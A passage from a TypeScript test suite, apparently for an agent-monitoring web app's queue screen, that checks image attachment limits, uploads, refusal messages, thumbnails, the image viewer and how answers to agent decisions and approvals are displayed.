    { name: "a file over 10 MB is named", count: 0, files: [file("shot-12.png", "png", 10 * 1024 * 1024 + 1)], added: [], line: "shot-12.png was not added: over 10 MB." },
    { name: "exactly 10 MB passes", count: 0, files: [file("big.png", "png", 10 * 1024 * 1024)], added: ["big.png"], line: null },
    { name: "several refused at once are counted", count: 0, files: [file("plan.pdf", null), file("logo.svg", null), file("huge.png", "png", 11 * 1024 * 1024)], added: [], line: "3 files were not added. Only PNG, JPEG, WebP or GIF, 10 MB each." },
    { name: "a refused type and the cap together are counted", count: 7, files: [file("plan.pdf", null), file("a.png", "png"), file("b.png", "png")], added: ["a.png"], line: "2 files were not added. Only PNG, JPEG, WebP or GIF, 10 MB each, 8 per order." },
    { name: "past eight on an answer the line names the answer", count: 7, noun: "answer", files: [file("a.png", "png"), file("b.png", "png"), file("c.png", "png")], added: ["a.png"], line: "Up to 8 images per answer: 2 were not added." },
    { name: "a refused type and the cap together on an answer name the answer", count: 7, noun: "answer", files: [file("plan.pdf", null), file("a.png", "png"), file("b.png", "png")], added: ["a.png"], line: "2 files were not added. Only PNG, JPEG, WebP or GIF, 10 MB each, 8 per answer." },
  ];
  for (const row of plans) {
    test(`adding files: ${row.name}`, () => {
      const plan = call<{ added: Array<{ name: string }>; refusal: string | null }>("getAddPlanQ", row.count, row.files, row.noun ?? "order");
      assert.deepEqual([plan.added.map((one) => one.name), plan.refusal], [row.added, row.line]);
    });
  }

  const counts = [
    { name: "three images in MB", shots: [shot(0), shot(1), shot(2, { bytes: 1258292 })], line: "3 images · 3.6 MB" },
    { name: "one small image in KB", shots: [shot(0, { bytes: 300 * 1024 })], line: "1 image · 300 KB" },
  ];
  for (const row of counts) test(`the count after the thumbnails: ${row.name}`, () => assert.equal(call("getImageCountLineQ", row.shots), row.line));

  // spec §9.8 / §10: what the note slot says about the images, when nothing else is said there
  const notes = [
    { name: "a file hangs over the box", shots: [shot(0)], isOver: true, note: { tone: "info", text: "Drop to add images.", retryKey: null } },
    { name: "a failed upload names the file and its cause, with Try again", shots: [shot(0), shot(2, { status: "failed", id: undefined, cause: "the monitor did not answer" })], isOver: false, note: { tone: "crit", text: "shot-3.png could not be uploaded: the monitor did not answer.", retryKey: "s2" } },
    { name: "uploads still running are counted", shots: [shot(0, { status: "uploading" }), shot(1, { status: "uploading" }), shot(2)], isOver: false, note: { tone: "info", text: "Uploading 2 images…", retryKey: null } },
    { name: "every image stored says nothing", shots: [shot(0)], isOver: false, note: null },
  ];
  for (const row of notes) test(`the image note: ${row.name}`, () => assert.deepEqual(call("getImageNoteQ", row.shots, row.isOver), row.note));

  const upload = async (status: number, answer: unknown) => {
    const requests: Array<{ url: string; method: string; type: string; body: unknown }> = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      URL: { createObjectURL: () => "blob:queue/1", revokeObjectURL: () => undefined },
      fetch: async (url: string, init: { method: string; headers: Record<string, string>; body: unknown }) => {
        requests.push({ url, method: init.method, type: init.headers["Content-Type"], body: init.body });
        return { status, json: async () => answer };
      },
    })) as ScreenModule;
    const png = new File([SAMPLE_IMAGE.png], "shot 1.png", { type: "image/heic" });
    let shots: unknown[] = [];
    const errors: unknown[] = [];
    await (module.putFilesQ as (deps: unknown) => Promise<void>)({
      files: [png], shots: [], setShots: (next: (prev: unknown[]) => unknown[]) => { shots = next(shots); }, putError: (error: unknown) => errors.push(error),
    });
    return { requests, shots: getPlain(shots) as Array<Record<string, unknown>>, errors, png };
  };

  test("an added image is uploaded as raw bytes under a fixed type with its name as a label, and its thumbnail then shows the stored copy", async () => {
    const result = await upload(201, { id: IMAGE_ID[0], name: "shot 1.png", type: "png", bytes: 76, width: 3, height: 2 });
    assert.deepEqual(result.requests.map(({ url, method, type }) => [url, method, type]), [["/api/queue/owner/images?name=shot%201.png", "POST", "application/octet-stream"]]);
    assert.equal(result.requests[0]?.body, result.png);
    assert.deepEqual(result.shots.map(({ name, status, id, src }) => ({ name, status, id, src })), [{ name: "shot 1.png", status: "stored", id: IMAGE_ID[0], src: `/api/queue/owner/images/${IMAGE_ID[0]}` }]);
    assert.deepEqual(result.errors, [null]);
  });

  // spec §4.5: a reload loses no draft → an image added after one never takes a restored image's key
  test("an image added after a reload stays apart from the restored ones: both thumbnails and both ids are kept", async () => {
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      URL: { createObjectURL: () => "blob:queue/1", revokeObjectURL: () => undefined },
      fetch: async () => ({ status: 201, json: async () => ({ id: IMAGE_ID[1], name: "after reload.png", type: "png", bytes: 76, width: 3, height: 2 }) }),
    })) as ScreenModule;
    let shots: Array<Record<string, unknown>> = [shot(0, { key: "shot-1" })];
    await (module.putFilesQ as (deps: unknown) => Promise<void>)({
      files: [new File([SAMPLE_IMAGE.png], "after reload.png", { type: "image/png" })], shots, putError: () => undefined,
      setShots: (next: (prev: unknown[]) => Array<Record<string, unknown>>) => { shots = next(shots); },
    });
    const ids = await (module.getStoredIdsQ as (shots: unknown[]) => Promise<string[] | null>)(shots);
    assert.equal(new Set(shots.map((one) => one.key)).size, 2, JSON.stringify(getPlain(shots)));
    assert.deepEqual([getPlain(shots).map((one) => [one.name, one.id]), getPlain(ids)], [[["shot-1.png", IMAGE_ID[0]], ["after reload.png", IMAGE_ID[1]]], [IMAGE_ID[0], IMAGE_ID[1]]]);
  });

  test("a refused upload keeps the thumbnail as failed with the server's cause", async () => {
    const result = await upload(415, { error: "unsupported_image", reason: "only PNG, JPEG, WebP or GIF images are taken" });
    assert.deepEqual(result.shots.map(({ status, cause }) => ({ status, cause })), [{ status: "failed", cause: "only PNG, JPEG, WebP or GIF images are taken" }]);
  });

  const report = (draft: Record<string, unknown>) => {
    const { calls, queue } = buildQueue();
    return { calls, tree: render("SheetFootQ", { item: buildItem({ kind: "report" }), draft, queue, isBusy: false, error: null }) };
  };

  test("a report's box shows each image with its remove button and the count, and takes more by its Add images button", () => {
    const { tree } = report({ text: "", images: [shot(0), shot(1)] });
    assert.deepEqual(findNodes(tree, (node) => node.type === "img").map((node) => [node.props.alt, node.props.src]), [["shot-1.png", shot(0).src], ["shot-2.png", shot(1).src]]);
    assert.deepEqual(findNodes(tree, (node) => /^Remove /.test(String(node.props?.["aria-label"]))).map((node) => node.props["aria-label"]), ["Remove shot-1.png", "Remove shot-2.png"]);
    assert.ok(collectText(tree).includes("2 images · 2.4 MB"), collectText(tree));
    assert.equal(findNodes(tree, (node) => node.props?.["aria-label"] === "Add images").length, 1);
    const [input] = findNodes(tree, (node) => node.type === "input" && node.props.type === "file");
    assert.deepEqual([input?.props.accept, input?.props.multiple], ["image/png,image/jpeg,image/webp,image/gif", true]);
  });

  // every open decision takes images beside its words, an approval-class decision included; a secret approval is decided by its option alone
  const secretApproval = buildItem({
    isApprovalClass: true,
    scanApproval: { state: "pending", lineCount: 1, expiresAt: "2099-11-27T05:50:00.000Z", path: "/Users/owner/Desktop/git/glass-atrium/monitor/src/server/config.ts", rule: "SEC-013", agentType: "glass-atrium-dev-front", requestId: "6f1c2a9e-4b7d-4e21-9c3a-8d5f0b2e7a14" },
  });
  const decisionBoxes = [
    { name: "a decision with a box", item: buildItem(), count: 1 },
    { name: "an approval-class decision with a box", item: buildItem({ isApprovalClass: true }), count: 1 },
    { name: "a secret approval", item: secretApproval, count: 0 },
  ];
  for (const row of decisionBoxes) {
    test(`the box and Add images on ${row.name}: ${row.count}`, () => {
      const tree = render("SheetFootQ", { item: row.item, draft: {}, queue: buildQueue().queue, isBusy: false, error: null });
      assert.deepEqual(
        [findNodes(tree, (node) => node.type === "textarea").length, findNodes(tree, (node) => node.props?.["aria-label"] === "Add images").length],
        [row.count, row.count],
      );
    });
  }

  const decision = (item: Record<string, unknown>, draft: Record<string, unknown>) => {
    const { calls, queue } = buildQueue();
    const tree = render("SheetFootQ", { item: buildItem(item), draft, queue, isBusy: false, error: null });
    const lines = (name: string) => byClass(tree, name).map((node) => getLineText(node).replace(/\s+/g, " ").trim());
    return { calls, tree, lines };
  };

  // spec §9.8 → On an answer: the option or the text is what the session acts on; the images ride with it
  const answerRows = [
    { name: "a picked option with stored images sends their ids beside the code", draft: { code: "R1", images: [shot(1), shot(0)] }, calls: [["answerItem", 41, { code: "R1", attachmentIds: [IMAGE_ID[1], IMAGE_ID[0]] }]] },
    { name: "images with neither an option nor a text ask for the answer", draft: { images: [shot(0)] }, calls: [["setDraft", 41, { error: "Pick an option or write an answer, then send." }]] },
  ];
  for (const row of answerRows) {
    test(`a decision with images: ${row.name}`, () => {
      const { calls, tree } = decision({}, row.draft);
      (buttonLabelled(tree, "Send answer")[0]?.props.onClick as () => void)();
      assert.deepEqual(getPlain(calls), row.calls);
    });
  }

  test("a decision's image refusal goes to its tray line's field and counts per answer, the note slot's field untouched", async () => {
    const { calls, queue } = buildQueue({ setImages: () => undefined });
    const full = Array.from({ length: 8 }, (_, index) => shot(0, { key: `s${index}` }));
    const tree = render("SheetFootQ", { item: buildItem(), draft: { images: full }, queue, isBusy: false, error: null });
    const [input] = findNodes(tree, (node) => node.type === "input" && node.props.type === "file");
    const pngs = [new File([SAMPLE_IMAGE.png], "a.png", { type: "image/png" })];
    (input?.props.onChange as (event: unknown) => void)({ target: { files: pngs, value: "" } });
    await new Promise((resolve) => setTimeout(resolve, 20));
    assert.deepEqual(getPlain(calls).filter(([name]) => name === "setDraft"), [["setDraft", 41, { imageError: "Up to 8 images per answer: 1 was not added." }]]);
  });

  // C-approval-line: no image, upload or refusal line ever takes the approval line's place; at rest the tray line and the note line say nothing
  const approvalRows = [
    { name: "an upload in flight and a missing answer", draft: { images: [shot(0, { status: "uploading" })], error: "Pick an option or write an answer, then send." }, tray: "Uploading 1 image…", note: "✕ Pick an option or write an answer, then send." },
    { name: "an image refused at the door", draft: { imageError: "plan.pdf was not added: only PNG, JPEG, WebP or GIF images." }, tray: "✕ plan.pdf was not added: only PNG, JPEG, WebP or GIF images.", note: "" },
    { name: "a stored image at rest", draft: { code: "R1", images: [shot(0)] }, tray: "", note: "" },
  ];
  for (const row of approvalRows) {
    test(`an approval-class decision with ${row.name} shows the approval line, the tray line and the note line apart, the images' ? beside them`, () => {
      const { lines, tree } = decision({ isApprovalClass: true }, row.draft);
      const reference = "images" in row.draft ? ["Reference only — not part of the approval."] : [];
      assert.deepEqual([lines("queue-approval-line"), getHints(tree), byClass(tree, "queue-thumbs").flatMap(getHints), lines("queue-tray-line"), lines("queue-note-text")],
        [["ℹ Approves the action once. No terminal prompt."], reference, reference, [row.tray], [row.note]]);
    });
  }

  // the letterhead names the session an answer goes to; a report's note line names it the same way: a name the session wrote with the page's mark element, a start directory's name with its label
  const footNameRows = [
    { name: "a report's Mark as read line, a self-named session", item: { kind: "report", options: [] }, session: {}, note: "Mark as read closes this report. glass-atrium (self-named) hears nothing.", marks: [SELF_MARK_CLASS] },
    { name: "a report's Mark as read line, a start-directory name", item: { kind: "report", options: [] }, session: { isNameRegistered: false }, note: "Mark as read closes this report. glass-atrium start directory hears nothing.", marks: [] },
  ];
  for (const row of footNameRows) {
    test(`the foot names its session as the letterhead does: ${row.name}`, () => {
      const tree = renderSheet({ item: buildItem({ ...row.item, session: buildSession(row.session) }), queue: buildQueue().queue });
      // the head's name without its id note, which the foot never carries
      const head = byClass(tree, "queue-letter-name").map((node) => getLineText(node).replace(byClass(node, "queue-letter-id").map(getLineText).join(""), "").trim());
      const notes = byClass(tree, "queue-note-text");
      const marks = notes.flatMap((note) => findNodes(note, (node) => collectText(node).trim() === "(self-named)" && typeof node.props?.className === "string"));
      const [note] = notes.map((node) => getLineText(node).replace(/\s+/g, " ").trim());
      assert.deepEqual([head.length, notes.length, note, note?.includes(head[0]!), marks.map((mark) => mark.props.className)], [1, 1, row.note, true, row.marks]);
    });
  }

  for (const row of [
    { name: "a name the session wrote", session: {}, head: "glass-atrium (self-named)" },
    { name: "a start directory's name", session: { isNameRegistered: false }, head: "glass-atrium start directory" },
  ]) {
    test(`a decision's head alone says who gets the answer, its note line silent with an option picked or none: ${row.name}`, () => {
      const shown = [{}, { code: "R1" }].map((draft) => {
        const tree = renderSheet({ item: buildItem({ isApprovalClass: true, session: buildSession(row.session) }), queue: buildQueue({ drafts: { 41: draft } }).queue });
        const head = byClass(tree, "queue-letter-name").map((node) => getLineText(node).replace(byClass(node, "queue-letter-id").map(getLineText).join(""), "").replace(/\s+/g, " ").trim());
        return { head, notes: byClass(tree, "queue-note-text").map(flat) };
      });
      assert.deepEqual(shown, [{ head: [row.head], notes: [""] }, { head: [row.head], notes: [""] }]);
    });
  }

  test("a plain decision carries no ? with a stored image: the reference hint is the approval's alone", () => {
    const { lines, tree } = decision({}, { code: "R1", images: [shot(0)] });
    assert.deepEqual([lines("queue-tray-line"), getHints(tree)], [[""], []]);
  });

  // spec §8: an image counts as content for the ink and for Mark as read; an order is text, so images alone are refused
  const reportRows = [
    { name: "images alone put the ink on Send order", draft: { images: [shot(0)] }, press: null, ink: "Send order", calls: [] },
    { name: "Mark as read with an image in the box says the order is unsent", draft: { images: [shot(0)] }, press: "Mark as read", ink: "Send order", calls: [["setDraft", 41, { error: "Unsent order in the field. Send it, or clear it first." }]] },
    { name: "Send order with images and no text asks for the order", draft: { images: [shot(0)] }, press: "Send order", ink: "Send order", calls: [["setDraft", 41, { error: "Write the order, then send." }]] },
    { name: "Send order with text and stored images sends their ids in order", draft: { text: "see the red box", images: [shot(1), shot(0)] }, press: "Send order", ink: "Send order", calls: [["settle", 41, "reply", { text: "see the red box", attachmentIds: [IMAGE_ID[1], IMAGE_ID[0]] }]] },
  ];
  for (const row of reportRows) {
    test(`a report with images: ${row.name}`, () => {
      const { calls, tree } = report(row.draft);
      const buttons = findNodes(tree, (node) => node.type === "button" && /\bbtn lg\b/.test(String(node.props.className)));
      assert.deepEqual(buttons.filter((node) => /\bprimary\b/.test(String(node.props.className))).map(nameOf), [row.ink]);
      if (row.press) (buttonLabelled(tree, row.press)[0]?.props.onClick as () => void)();
      assert.deepEqual(getPlain(calls), row.calls);
    });
  }

  test("an order send with stored images posts their ids beside the text", async () => {
    const posts: unknown[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      fetch: async (_url: string, init: { body: string }) => { posts.push(JSON.parse(init.body)); return { status: 201, json: async () => ({ items: [] }) }; },
    })) as ScreenModule;
    let composer: Record<string, unknown> = { text: "rebase on main", isBusy: false, error: null, images: [shot(0)] };
    await (module.sendMessageQ as (deps: unknown) => Promise<boolean>)({
      body: { sessionIds: [SESSION_ID], text: "rebase on main" }, names: ["harbor"], shots: [shot(0)],
      setComposer: (next: (prev: Record<string, unknown>) => Record<string, unknown>) => { composer = next(composer); }, setStatus: () => undefined, onSent: () => undefined,
    });
    const orders = (getPlain(posts) as Array<Record<string, unknown>>).map(({ sendKey: _sendKey, ...order }) => order);
    assert.deepEqual(orders, [{ sessionIds: [SESSION_ID], text: "rebase on main", attachmentIds: [IMAGE_ID[0]] }]);
    assert.deepEqual(getPlain(composer), { text: "", isBusy: false, error: null });
  });

  test("an order send with an image that failed to upload posts nothing and keeps the box", async () => {
    const posts: unknown[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      fetch: async (_url: string, init: { body: string }) => { posts.push(JSON.parse(init.body)); return { status: 201, json: async () => ({ items: [] }) }; },
    })) as ScreenModule;
    const failed = shot(0, { status: "failed", id: undefined, cause: "the monitor did not answer" });
    let composer: Record<string, unknown> = { text: "rebase on main", isBusy: false, error: null, images: [failed] };
    const isDone = await (module.sendMessageQ as (deps: unknown) => Promise<boolean>)({
      body: { sessionIds: [SESSION_ID], text: "rebase on main" }, names: ["harbor"], shots: [failed],
      setComposer: (next: (prev: Record<string, unknown>) => Record<string, unknown>) => { composer = next(composer); }, setStatus: () => undefined, onSent: () => undefined,
    });
    assert.deepEqual([isDone, posts.length, (getPlain(composer) as { text: string; isBusy: boolean }).text, (getPlain(composer) as { isBusy: boolean }).isBusy], [false, 0, "rebase on main", false]);
  });
});

describe("images in an order's bubble", () => {
  const images = [0, 1, 2].map((index) => ({ id: IMAGE_ID[index], name: `shot-${index + 1}.png`, type: "png", bytes: 1258291, width: 2880, height: 1800, uploader: "owner" }));
  const order = buildItem({ id: 81, kind: "message", title: "Order", body: "see the red box", options: [], status: "delivered", answeredAt: "2026-11-13T05:40:00.000Z", attachments: images });

  test("the images sit inside the bubble under the text, each a button naming its place and file that opens the viewer at it", () => {
    const opened: unknown[] = [];
    const tree = render("OrderEntryQ", { entry: { id: 81, item: order, copies: [order] }, onResend: () => undefined, onOpenImage: (...args: unknown[]) => opened.push(args) });
    const [bubble] = findNodes(tree, (node) => String(node.props?.className).startsWith("queue-bubble"));
    assert.ok(bubble, "bubble rendered");
    const buttons = findNodes(bubble as RenderedNode, (node) => node.type === "button" && /^Open image /.test(String(node.props["aria-label"])));
    assert.deepEqual(buttons.map((node) => node.props["aria-label"]), ["Open image 1 of 3: shot-1.png", "Open image 2 of 3: shot-2.png", "Open image 3 of 3: shot-3.png"]);
    assert.deepEqual(findNodes(bubble as RenderedNode, (node) => node.type === "img").map((node) => node.props.src), images.map((image) => `/api/queue/owner/images/${image.id}`));
    (buttons[1]?.props.onClick as () => void)();
    assert.deepEqual(getPlain(opened), [[images, 1]]);
  });

  // a reply's images link to the report it answers, beside the session's own → the bubble draws the owner's alone
  test("a reply's bubble draws the owner's images alone, never the replied report's own", () => {
    const reply = buildItem({ id: 101, kind: "report", title: "Shipped", body: "Shipped.", options: null, status: "answered", answer: { code: null, text: "see the red box" }, answeredAt: "2026-11-13T05:40:00.000Z", sendId: "s", attachments: [{ ...images[0], uploader: "session" }, images[1], images[2]] });
    const tree = render("OrderEntryQ", { entry: { id: 101, item: reply, copies: [reply] }, onResend: () => undefined, onOpenImage: () => undefined });
    assert.deepEqual(findNodes(tree, (node) => node.type === "img").map((node) => node.props.src), [images[1], images[2]].map((image) => `/api/queue/owner/images/${image?.id}`));
  });

  test("an order with no images draws no image row", () => {
    const tree = render("OrderEntryQ", { entry: { id: 82, item: { ...order, attachments: [] }, copies: [order] }, onResend: () => undefined, onOpenImage: () => undefined });
    assert.equal(findNodes(tree, (node) => node.type === "img").length, 0);
  });

  test("the viewer shows one image fitted in the fullscreen surface with its name, size and place", () => {
    const tree = render("ImageViewerQ", { images, index: 1, onStep: () => undefined, onClose: () => undefined });
    const [surface] = findNodes(tree, (node) => node.props?.atom === "DetailSurface");
    assert.equal(surface?.props.variant, "fullscreen");
    assert.deepEqual(findNodes(tree, (node) => node.type === "img").map((node) => [node.props.src, node.props.alt]), [[`/api/queue/owner/images/${IMAGE_ID[1]}`, "shot-2.png"]]);
    assert.equal(getLineText(byClass(tree, "queue-viewer-name")[0] as RenderedNode), "shot-2.png · 1.2 MB · 2 of 3");
  });

  // the bar's controls in drawn order: the zoom, step back, step on, download through the serve route's flag, close
  test("the viewer's bar holds Zoom out, Zoom in, Fit, Previous, Next, a Download link to the image's serve route with the download flag, and Close", () => {
    const tree = render("ImageViewerQ", { images, index: 1, onStep: () => undefined, onClose: () => undefined });
    const controls = byClass(tree, "btn").map((node) => [node.type, node.props["aria-label"], node.props.title, node.props.href ?? null, node.props.download ?? null]);
    assert.deepEqual(controls, [
      ["button", "Zoom out", "Zoom out (-)", null, null],
      ["button", "Zoom in", "Zoom in (+)", null, null],
      ["button", "Fit to window", "Fit to window (0)", null, null],
      ["button", "Previous image", "Previous image (←)", null, null],
      ["button", "Next image", "Next image (→)", null, null],
      ["a", "Download image", "Download image", `/api/queue/owner/images/${IMAGE_ID[1]}?download=1`, true],
      ["button", "Close", "Close (Esc)", null, null],
    ]);
  });

  test("a thumbnail's picture loads lazily and decodes off the main thread inside its fixed square", () => {
    const tree = render("BubbleImageQ", { image: images[0], label: "Open image 1 of 3: shot-1.png", onOpen: () => undefined });
    assert.deepEqual(findNodes(tree, (node) => node.type === "img").map((node) => [node.props.loading, node.props.decoding]), [["lazy", "async"]]);
  });

  // spec §9.8 → Opening one large: Left / Right step through one order's images and stop at its ends
  const steps = [
    { name: "Right moves to the next", index: 0, key: "ArrowRight", next: 1 },
    { name: "Left moves to the previous", index: 2, key: "ArrowLeft", next: 1 },
    { name: "Right on the last stays", index: 2, key: "ArrowRight", next: null },
    { name: "Left on the first stays", index: 0, key: "ArrowLeft", next: null },
    { name: "another key does not step", index: 1, key: "ArrowDown", next: null },
  ];
  for (const row of steps) test(`viewer keys: ${row.name}`, () => assert.equal(call("getSteppedIndexQ", row.index, 3, row.key), row.next));
});

// spec §7, §9.8 → On an answer → Afterwards: the images the session received, under Your answer, on the sheet in delivery and once handled
describe("images on an answer", () => {
  const images = [0, 1].map((index) => ({ id: IMAGE_ID[index], name: `shot-${index + 1}.png`, type: "png", bytes: 1258291, width: 2880, height: 1800, uploader: "owner" }));
  const answered = (overrides: Record<string, unknown>) => buildItem({ status: "answered", answer: { code: "R1", text: "after the deploy" }, answeredAt: "2026-11-12T12:26:40.118Z", attachments: images, ...overrides });
  const reference = "Reference only — not part of the approval.";

  const rows = [
    { name: "a plain decision's answer shows its thumbnails with no ?", item: answered({}), opens: ["Open image 1 of 2: shot-1.png", "Open image 2 of 2: shot-2.png"], hasReference: false },
    { name: "an approval's answer shows its thumbnails and the reference hint behind the ? beside them", item: answered({ isApprovalClass: true }), opens: ["Open image 1 of 2: shot-1.png", "Open image 2 of 2: shot-2.png"], hasReference: true },
    { name: "a handled approval's answer keeps its thumbnails and the ? beside them", item: answered({ isApprovalClass: true }), isDone: true, opens: ["Open image 1 of 2: shot-1.png", "Open image 2 of 2: shot-2.png"], hasReference: true },
    { name: "an answer with no images draws no row and no ?", item: answered({ isApprovalClass: true, attachments: [] }), opens: [], hasReference: false },
  ];
  for (const row of rows) {
    test(`under Your answer: ${row.name}`, () => {
      const tree = render("YourAnswerQ", { item: row.item, isDone: row.isDone });
      const opens = findNodes(tree, (node) => node.type === "button" && /^Open image /.test(String(node.props["aria-label"])));
      assert.deepEqual([opens.map((node) => node.props["aria-label"]), findNodes(tree, (node) => node.type === "img").map((node) => node.props.src), byClass(tree, "queue-answer-images").flatMap(getHints)],
        [row.opens, row.opens.map((_, index) => `/api/queue/owner/images/${IMAGE_ID[index]}`), row.hasReference ? [reference] : []]);
    });
  }

  test("an answered decision's images, the session's and the owner's together, ride its row's title and accessible name, its fact column unchanged", () => {
    const item = answered({ attachments: [...images, { ...images[0], id: IMAGE_ID[2], uploader: "session" }] });
    assert.deepEqual(call("getRowCellsQ", { item, copies: [item] }, false), { tags: [], fact: "Answer R1", extras: ["3 images"] });
  });
});

// a session's images ride its item, the owner's his answer → the two never share one row or one viewer
describe("a session's images on its item", () => {
  const view = (index: number, uploader: string) => ({ id: IMAGE_ID[index], name: `shot-${index + 1}.png`, type: "png", bytes: 1258291, width: 2880, height: 1800, uploader });
  const src = (index: number) => `/api/queue/owner/images/${IMAGE_ID[index]}`;
  const getRowSources = (tree: RenderedNode) => byClass(tree, "queue-bubble-images").map((row) => findNodes(row, (node) => node.type === "img").map((node) => node.props.src));
  // the text, the image rows, the documents line and the question's option list, in drawn order
  const getParts = (tree: RenderedNode) => findNodes(tree, (node) => node.props?.atom === "ProseText" || String(node.props?.className ?? "").split(" ").includes("queue-bubble-images")
    || (node.type === "p" && getLineText(node).startsWith("Documents: ")) || (node.type === "ul" && node.props?.className === "prose-text"))
    .map((node) => (node.props?.atom === "ProseText" ? "text" : node.type === "div" ? "images" : node.type === "p" ? "documents" : "options"));
  const report = { kind: "report", options: null, recommendedCode: null, linkedDocIds: [44071] };
  const answered = { status: "answered", answer: { code: "R1", text: "after the deploy" }, answeredAt: "2026-11-12T12:26:40.118Z" };

  const rows = [
    { name: "an open report: its text, its images, then the documents line", item: buildItem({ ...report, attachments: [view(0, "session"), view(1, "session")] }), parts: ["text", "images", "documents"], rows: [[src(0), src(1)]] },
    { name: "a handled report keeps the same order", item: buildItem({ ...report, status: "seen", closedAt: "2026-11-12T13:00:00.000Z", attachments: [view(0, "session")] }), isDone: true, parts: ["text", "images", "documents"], rows: [[src(0)]] },
    { name: "an open decision: its text, its images, then the documents line", item: buildItem({ linkedDocIds: [44071], attachments: [view(0, "session")] }), parts: ["text", "images", "documents"], rows: [[src(0)]] },
    { name: "a report with no images draws no row", item: buildItem({ ...report, attachments: [] }), parts: ["text", "documents"], rows: [] },
    { name: "an answered decision: the owner's under his answer, the session's in the question's fold under its text", item: buildItem({ ...answered, attachments: [view(0, "session"), view(1, "owner"), view(2, "owner")] }), parts: ["text", "images", "text", "images", "options"], rows: [[src(1), src(2)], [src(0)]] },
  ];
  for (const row of rows) {
    test(`on the sheet: ${row.name}`, () => {
      const tree = renderSheet({ item: row.item, queue: buildQueue().queue, cliPath: CLI_PATH, isDone: row.isDone ?? false });
      assert.deepEqual({ parts: getParts(tree), rows: getRowSources(tree) }, { parts: row.parts, rows: row.rows });
    });
  }

  test("the question's fold holds the session's images alone, each opening a viewer of the session's images", () => {
    const tree = render("OriginalQuestionQ", { item: buildItem({ ...answered, attachments: [view(0, "session"), view(1, "owner"), view(2, "session")] }) });
    const opens = findNodes(tree, (node) => node.type === "button" && /^Open image /.test(String(node.props["aria-label"])));
    assert.deepEqual([opens.map((node) => node.props["aria-label"]), getRowSources(tree)], [["Open image 1 of 2: shot-1.png", "Open image 2 of 2: shot-3.png"], [[src(0), src(2)]]]);
  });
});

// spec §5 → Where it renders: each surface's text through ProseText, its fence fold on only where the table folds (C-no-fold-on-decisions)
describe("which text surfaces fold a long fence", () => {
  const answered = { status: "answered", answer: { code: "R1", text: "after the deploy" }, answeredAt: "2026-11-12T12:26:40.118Z", attachments: [] };
  const report = { kind: "report", body: "Shipped.", options: null, recommendedCode: null };
  const handled = { status: "seen", closedAt: "2026-11-12T13:00:00.000Z" };
  const order = buildItem({ ...report, status: "answered", answer: { code: null, text: "ship it" }, answeredAt: "2026-11-12T12:26:40.118Z", sendId: "s" });
  const rows = [
    { name: "an open decision's text stays whole", item: buildItem(), folds: [["Two orders keep the shadow DB green.", false]] },
    { name: "an open approval-class decision's text stays whole", item: buildItem({ isApprovalClass: true }), folds: [["Two orders keep the shadow DB green.", false]] },
    { name: "In delivery: the owner's answer and the folded question both stay whole", item: buildItem(answered), folds: [["after the deploy", false], ["Two orders keep the shadow DB green.", false]] },
    { name: "a handled answered decision: the owner's answer folds, the question stays whole", item: buildItem({ ...answered, ...handled, status: "delivered" }), isDone: true, folds: [["after the deploy", true], ["Two orders keep the shadow DB green.", false]] },
    { name: "a handled decision that ended unanswered keeps its question whole", item: buildItem({ ...handled, status: "withdrawn" }), isDone: true, folds: [["Two orders keep the shadow DB green.", false]] },
    { name: "an open report's text folds", item: buildItem(report), folds: [["Shipped.", true]] },
    { name: "a handled report's text folds", item: buildItem({ ...report, ...handled }), isDone: true, folds: [["Shipped.", true]] },
  ];
  const getFolds = (tree: RenderedNode) => findNodes(tree, (node) => node.props?.atom === "ProseText").map((node) => [node.props.text, node.props.canFoldCode]);
  for (const row of rows) {
    test(`on the sheet: ${row.name}`, () => {
      assert.deepEqual(getFolds(renderSheet({ item: row.item, queue: buildQueue().queue, cliPath: CLI_PATH, isDone: row.isDone ?? false })), row.folds);
    });
  }

  test("in Orders: the owner's text in its bubble folds", () => {
    const tree = render("OrderEntryQ", { entry: { id: 81, item: order, copies: [order] }, onResend: () => undefined, onOpenImage: () => undefined });
    assert.deepEqual(getFolds(tree), [["ship it", true]]);
  });
});

// the review of the built page against mockup v5 and spec 44063 (§4.2, §4.3, §7, §9.1–§9.4, §10)
describe("marks and counts on the desk", () => {
  test("the All sessions band shows no count at zero, and a failed receipt as the warn mark in its tag column, named and titled by its count", () => {
    const bandOf = (notReceived: number, awaiting: number) => render("AllSessionsBandQ", {
      rows: [buildSessionRow({ count: { awaiting, inDelivery: 0 } })], sessions: { selectedIds: [], setSelectedIds: () => undefined },
      view: { scope: "" }, notReceived, onScope: () => undefined,
    });
    const badges = (tree: RenderedNode) => findNodes(tree, (node) => node.props?.atom === "Badge").map((node) => ({ text: collectText(node).replace(/\s+/g, " ").trim(), title: node.props.title }));
    assert.deepEqual(badges(bandOf(0, 0)), []);
    const [tag] = findNodes(bandOf(1, 3), (node) => String(node.props?.className ?? "").startsWith("queue-rail-tag"));
    const [mark] = findNodes(tag as RenderedNode, (node) => node.props?.role === "img");
    assert.deepEqual([badges(bandOf(1, 3)), mark?.props["aria-label"], mark?.props.title], [[{ text: "3", title: undefined }], "1 not received", "1 not received"]);
  });

  test("the nav item carries no badge while nothing waits and nothing deviates", () => {
    const ready = (awaiting: number, deviations: number) => ({ status: "ready", data: { awaiting, deviations } });
    assert.deepEqual([call("getQueueNavBadge", ready(0, 0)), Object.keys(call("getQueueNavBadge", ready(0, 1)))], [{}, ["queue"]]);
  });
});

describe("In delivery rows", () => {
  const answered = (status: string, overrides: Record<string, unknown> = {}) => buildItem({ status, answer: { code: "R1" }, answeredAt: "2026-11-12T12:26:40.118Z", ...overrides });
  const rows = [
    { name: "a copy not yet received shows the route word alone", item: answered("answered"), cells: { tags: [], fact: "Answer R1", extras: [] } },
    {
      name: "a copy its session missed counts one missed in the tag column",
      item: answered("answered", { ...buildMisses(1), session: buildSession({ state: "live", isWaiting: true }) }),
      cells: { tags: [{ glyph: "warn", count: 1, word: "1 missed" }], fact: "Answer R1", extras: [] },
    },
    { name: "a copy not received counts one in the tag column", item: answered("unacked", { canResend: true }), cells: { tags: [{ glyph: "warn", count: 1, word: "1 not received" }], fact: "Answer R1", extras: [] } },
    {
      name: "a copy whose session does not listen counts one next turn in the tag column",
      item: answered("answered", { session: buildSession({ state: "live", isWaiting: false }) }),
